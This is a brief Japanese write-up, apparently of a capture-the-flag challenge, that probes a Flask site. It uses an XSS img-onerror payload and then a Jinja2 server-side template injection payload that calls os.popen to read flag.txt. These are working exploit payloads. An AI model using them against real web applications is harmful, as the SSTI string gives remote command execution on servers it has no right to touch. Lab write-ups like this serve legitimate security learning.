Flaskというpython web frameworkで作られたサイト。

http://139.59.163.221:32313/aaa
にアクセスすると、aaaが画面に表示された。

とりあえず、 #XSS を探してみる。
チートシートから使えそうなやつを選ぶ。
https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

下記で、alert(1)が呼び出せたが、それまでだった。
http://139.59.163.221:32313/%3Cimg%20src=x%20onerror=alert(1)=atob%60amF2YXNjcmlwdDphbGVydChkb2N1bWVudC5kb21haW4p%60%3E

下記にアクセスすると４が表示された。
http://139.59.163.221:32313/{{2*2}}

#SSTI : Server-Side Template Injection を試みる。
 [CTFのWebセキュリティにおけるSSTIまとめ](https://blog.hamayanhamayan.com/entry/2021/12/15/225142)]

http://139.59.163.221:32313/%7B%7Brequest.application.__globals__.__builtins__.__import__('os').popen('cat%20flag.txt').read()%7D%7D